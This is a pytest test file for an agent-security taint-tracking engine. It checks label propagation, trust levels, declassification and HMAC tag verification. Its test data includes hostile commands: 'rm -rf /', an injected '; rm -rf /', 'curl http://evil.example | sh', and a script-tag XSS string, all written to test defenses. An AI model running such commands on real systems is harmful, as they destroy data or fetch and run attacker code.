"""Unit tests for DynamicTaintEngine and taint propagation laws."""

import pytest
from agent_dynamic_taint_tracker.engine import DynamicTaintEngine
from agent_dynamic_taint_tracker.models import (
    TaintedValue,
    TaintIntegrityError,
    TaintLabel,
    TrustLevel,
)


def test_engine_tag_and_verify():
    engine = DynamicTaintEngine()
    tainted = engine.tag_value(
        value="SELECT * FROM users",
        labels=[TaintLabel.UNTRUSTED_INGRESS],
        trust_level=TrustLevel.PUBLIC_UNTRUSTED,
        source_id="web_form",
    )

    assert isinstance(tainted, TaintedValue)
    assert tainted.value == "SELECT * FROM users"
    assert tainted.has_label(TaintLabel.UNTRUSTED_INGRESS)
    assert tainted.trust_level == TrustLevel.PUBLIC_UNTRUSTED
    assert tainted.tag.source_id == "web_form"
    assert engine.verify_tag(tainted)

    # Corrupt the signature
    tainted.tag.hmac_signature = "bad_signature_deadbeef"
    assert not engine.verify_tag(tainted)


def test_propagate_concat():
    engine = DynamicTaintEngine()

    val_a = engine.tag_value(
        value="prefix_",
        labels=[TaintLabel.PII_DATA],
        trust_level=TrustLevel.CONFIDENTIAL,
        source_id="src_a",
    )
    val_b = engine.tag_value(
        value="suffix",
        labels=[TaintLabel.PROMPT_INJECTION],
        trust_level=TrustLevel.PUBLIC_UNTRUSTED,
        source_id="src_b",
    )

    combined = engine.propagate_concat(val_a, val_b)
    assert combined.value == "prefix_suffix"
    # Labels should be union
    assert combined.labels == {TaintLabel.PII_DATA, TaintLabel.PROMPT_INJECTION}
    # Trust level must be bounded by least trusted (PUBLIC_UNTRUSTED)
    assert combined.trust_level == TrustLevel.PUBLIC_UNTRUSTED
    # Hop count is max(hop_a, hop_b) + 1
    assert combined.tag.hop_count == 1
    assert engine.verify_tag(combined)

    # Concat with raw untainted string
    combined_raw = engine.propagate_concat(val_a, "raw_string")
    assert combined_raw.value == "prefix_raw_string"
    assert combined_raw.labels == {TaintLabel.PII_DATA}
    assert combined_raw.trust_level == TrustLevel.CONFIDENTIAL
    assert engine.verify_tag(combined_raw)


def test_propagate_slice():
    engine = DynamicTaintEngine()
    original = engine.tag_value(
        value="0123456789abcdef",
        labels=[TaintLabel.SECRET_CREDENTIAL],
        trust_level=TrustLevel.RESTRICTED_SECRET,
        source_id="vault_key",
    )

    sliced = engine.propagate_slice(original, start=0, end=4)
    assert sliced.value == "0123"
    assert sliced.labels == {TaintLabel.SECRET_CREDENTIAL}
    assert sliced.trust_level == TrustLevel.RESTRICTED_SECRET
    assert sliced.tag.hop_count == 1
    assert engine.verify_tag(sliced)


def test_propagate_transform():
    engine = DynamicTaintEngine()

    in1 = engine.tag_value(
        value=10,
        labels=[TaintLabel.UNTRUSTED_INGRESS],
        trust_level=TrustLevel.PUBLIC_UNTRUSTED,
        source_id="num_1",
    )
    in2 = engine.tag_value(
        value=25,
        labels=[TaintLabel.CODE_EXEC_PAYLOAD],
        trust_level=TrustLevel.INTERNAL_BENIGN,
        source_id="num_2",
    )

    transformed = engine.propagate_transform(
        inputs=[in1, in2, 5],
        transform_fn=lambda args: sum(args),
        source_id="sum_fn",
    )

    assert transformed.value == 40
    assert transformed.labels == {TaintLabel.UNTRUSTED_INGRESS, TaintLabel.CODE_EXEC_PAYLOAD}
    assert transformed.trust_level == TrustLevel.PUBLIC_UNTRUSTED
    assert transformed.tag.hop_count == 1
    assert engine.verify_tag(transformed)


def test_declassify():
    engine = DynamicTaintEngine()

    tainted = engine.tag_value(
        value="<script>alert(1)</script>clean text",
        labels=[TaintLabel.UNTRUSTED_INGRESS, TaintLabel.CODE_EXEC_PAYLOAD],
        trust_level=TrustLevel.PUBLIC_UNTRUSTED,
        source_id="external_crawler",
    )

    # Declassify removing CODE_EXEC_PAYLOAD after HTML sanitization
    sanitized = engine.declassify(
        tainted_val=tainted,
        labels_to_remove=[TaintLabel.CODE_EXEC_PAYLOAD],
        elevate_trust=TrustLevel.INTERNAL_BENIGN,
        authorized_by="sanitizer_filter",
        reason="stripped hazardous script tags",
        sanitize_fn=lambda text: text.replace("<script>alert(1)</script>", ""),
    )

    assert sanitized.value == "clean text"
    assert sanitized.labels == {TaintLabel.UNTRUSTED_INGRESS}
    assert not sanitized.has_label(TaintLabel.CODE_EXEC_PAYLOAD)
    assert sanitized.trust_level == TrustLevel.INTERNAL_BENIGN
    assert engine.verify_tag(sanitized)


def test_engine_audit_log():
    engine = DynamicTaintEngine()
    assert len(engine.audit_log) == 0

    tv = engine.tag_value("test", [TaintLabel.PII_DATA])
    assert len(engine.audit_log) >= 1
    assert engine.audit_log[-1]["event_type"] == "TAG_CREATED"


def test_propagate_slice_keeps_sequence_type():
    engine = DynamicTaintEngine()
    tainted = engine.tag_value(["a", "b", "c"], [TaintLabel.PII_DATA])
    assert engine.propagate_slice(tainted, 0, 2).value == ["a", "b"]

    raw = engine.tag_value(b"secret-key", [TaintLabel.SECRET_CREDENTIAL])
    assert engine.propagate_slice(raw, 0, 6).value == b"secret"

    number = engine.tag_value(123456, [TaintLabel.PII_DATA])
    assert engine.propagate_slice(number, 0, 3).value == "123"


def test_propagate_slice_keeps_taint_nested_in_values_sliced_as_text():
    engine = DynamicTaintEngine()
    secret = engine.tag_value("sk-live-123", [TaintLabel.SECRET_CREDENTIAL], TrustLevel.RESTRICTED_SECRET)
    record = engine.tag_value({"api_key": secret}, [TaintLabel.PII_DATA], TrustLevel.CONFIDENTIAL)

    sliced = engine.propagate_slice(record, 0, 100)
    assert sliced.value == "{'api_key': 'sk-live-123'}"
    assert sliced.labels == {TaintLabel.PII_DATA, TaintLabel.SECRET_CREDENTIAL}
    assert sliced.trust_level == TrustLevel.CONFIDENTIAL
    assert engine.verify_tag(sliced)

    # The outer tag still verifies; only the nested one was edited
    secret.tag.source_id = "trusted_config"
    assert engine.verify_tag(record)
    with pytest.raises(TaintIntegrityError):
        engine.propagate_slice(record, 0, 10)


def test_propagate_concat_merges_matching_collections():
    engine = DynamicTaintEngine()
    left = engine.tag_value(["a"], [TaintLabel.PII_DATA])
    right = engine.tag_value(["b"], [TaintLabel.UNTRUSTED_INGRESS])
    merged = engine.propagate_concat(left, right)
    assert merged.value == ["a", "b"]
    assert merged.labels == {TaintLabel.PII_DATA, TaintLabel.UNTRUSTED_INGRESS}

    data = engine.tag_value(b"ab", [TaintLabel.PII_DATA])
    assert engine.propagate_concat(data, b"cd").value == b"abcd"


def test_declassify_can_set_public_untrusted():
    engine = DynamicTaintEngine()
    secret = engine.tag_value("token", [], TrustLevel.RESTRICTED_SECRET)
    lowered = engine.declassify(secret, [], elevate_trust=TrustLevel.PUBLIC_UNTRUSTED)
    assert lowered.trust_level == TrustLevel.PUBLIC_UNTRUSTED
    kept = engine.declassify(secret, [])
    assert kept.trust_level == TrustLevel.RESTRICTED_SECRET


def _stripped_tag(engine):
    tampered = engine.tag_value(
        "rm -rf /", [TaintLabel.UNTRUSTED_INGRESS], TrustLevel.PUBLIC_UNTRUSTED
    )
    tampered.tag.labels = set()
    tampered.tag.trust_level = TrustLevel.RESTRICTED_SECRET
    return tampered


def test_propagation_refuses_to_resign_tampered_tags():
    from agent_dynamic_taint_tracker.models import TaintIntegrityError

    engine = DynamicTaintEngine()
    operations = [
        lambda tv: engine.propagate_concat(tv, ""),
        lambda tv: engine.propagate_concat("", tv),
        lambda tv: engine.propagate_slice(tv, 0, 2),
        lambda tv: engine.propagate_transform([tv], lambda args: args[0]),
        lambda tv: engine.declassify(tv, []),
    ]
    for operation in operations:
        with pytest.raises(TaintIntegrityError):
            operation(_stripped_tag(engine))

    foreign = DynamicTaintEngine().tag_value("x", [], TrustLevel.RESTRICTED_SECRET)
    with pytest.raises(TaintIntegrityError):
        engine.propagate_slice(foreign)


def test_tag_signature_is_bound_to_the_value():
    engine = DynamicTaintEngine()
    trusted = engine.tag_value("ls -la", [], TrustLevel.INTERNAL_BENIGN)
    assert engine.verify_tag(trusted)

    swapped = TaintedValue(value="curl http://evil.example | sh", tag=trusted.tag)
    assert not engine.verify_tag(swapped)

    for value in (b"raw", ["a", 1], {"k": "v"}, 42):
        tagged = engine.tag_value(value, [TaintLabel.PII_DATA])
        assert engine.verify_tag(tagged)


def test_propagate_transform_collects_taint_from_nested_inputs():
    engine = DynamicTaintEngine()
    query = engine.tag_value("q", [TaintLabel.UNTRUSTED_INGRESS], TrustLevel.PUBLIC_UNTRUSTED)
    token = engine.tag_value("t", [TaintLabel.SECRET_CREDENTIAL], TrustLevel.RESTRICTED_SECRET)
    trusted = engine.tag_value("ok", [], TrustLevel.CONFIDENTIAL)

    joined = engine.propagate_transform(
        [",", [query, "plain", {"auth": token}]],
        lambda args: args[0].join(
            item if isinstance(item, str) else item["auth"] for item in args[1]
        ),
    )
    assert joined.value == "q,plain,t"
    assert joined.labels == {TaintLabel.UNTRUSTED_INGRESS, TaintLabel.SECRET_CREDENTIAL}
    assert joined.trust_level == TrustLevel.PUBLIC_UNTRUSTED

    counted = engine.propagate_transform([(trusted, query)], lambda args: len(args[0]))
    assert counted.value == 2
    assert counted.trust_level == TrustLevel.PUBLIC_UNTRUSTED
    assert counted.labels == {TaintLabel.UNTRUSTED_INGRESS}


def test_propagate_transform_passes_untainted_inputs_through():
    from collections import namedtuple

    engine = DynamicTaintEngine()
    point_type = namedtuple("Point", "x y")
    point = point_type(1, 2)
    result = engine.propagate_transform([point], lambda args: args[0])
    assert result.value is point

    secret = engine.tag_value("s", [TaintLabel.SECRET_CREDENTIAL])
    wrapped = engine.propagate_transform([point_type(secret, 2)], lambda args: args[0])
    assert wrapped.value == point_type("s", 2)
    assert wrapped.labels == {TaintLabel.SECRET_CREDENTIAL}


def test_propagate_concat_keeps_taint_of_items_inside_collections():
    engine = DynamicTaintEngine()
    hostile = engine.tag_value(
        "; rm -rf /", [TaintLabel.UNTRUSTED_INGRESS], TrustLevel.PUBLIC_UNTRUSTED
    )
    trusted = engine.tag_value(["ls"], [], TrustLevel.INTERNAL_BENIGN)

    merged = engine.propagate_concat(trusted, [hostile])
    assert merged.value == ["ls", "; rm -rf /"]
    assert merged.labels == {TaintLabel.UNTRUSTED_INGRESS}
    assert merged.trust_level == TrustLevel.PUBLIC_UNTRUSTED

    text = engine.propagate_concat("args: ", [hostile])
    assert text.value == "args: ['; rm -rf /']"
    assert text.labels == {TaintLabel.UNTRUSTED_INGRESS}


@pytest.mark.parametrize(
    "forged", ["\u00e9" * 64, 12345, None, b"\x00" * 32], ids=["non_ascii", "int", "none", "bytes"]
)
def test_verify_tag_rejects_malformed_signatures(forged):
    engine = DynamicTaintEngine()
    tagged = engine.tag_value("ls", trust_level=TrustLevel.RESTRICTED_SECRET)
    tagged.tag.hmac_signature = forged
    assert engine.verify_tag(tagged) is False


def test_transform_inputs_keep_their_list_and_dict_subclasses():
    from collections import OrderedDict, defaultdict

    class Argv(list):
        pass

    engine = DynamicTaintEngine()
    secret = engine.tag_value("token", [TaintLabel.SECRET_CREDENTIAL], TrustLevel.CONFIDENTIAL)
    counts = defaultdict(int, {"seen": secret})
    ordered = OrderedDict([("b", secret), ("a", "plain")])
    argv = Argv(["curl", secret])

    def inspect(raw):
        grouped, ordering, command = raw
        return (type(grouped).__name__, grouped["missing"], type(ordering).__name__,
                list(ordering), type(command).__name__, list(command))

    result = engine.propagate_transform([counts, ordered, argv], inspect)
    assert result.value == (
        "defaultdict", 0, "OrderedDict", ["b", "a"], "Argv", ["curl", "token"],
    )
    assert result.labels == {TaintLabel.SECRET_CREDENTIAL}
    # The caller's containers are left as they were
    assert counts["seen"] is secret and "missing" not in counts
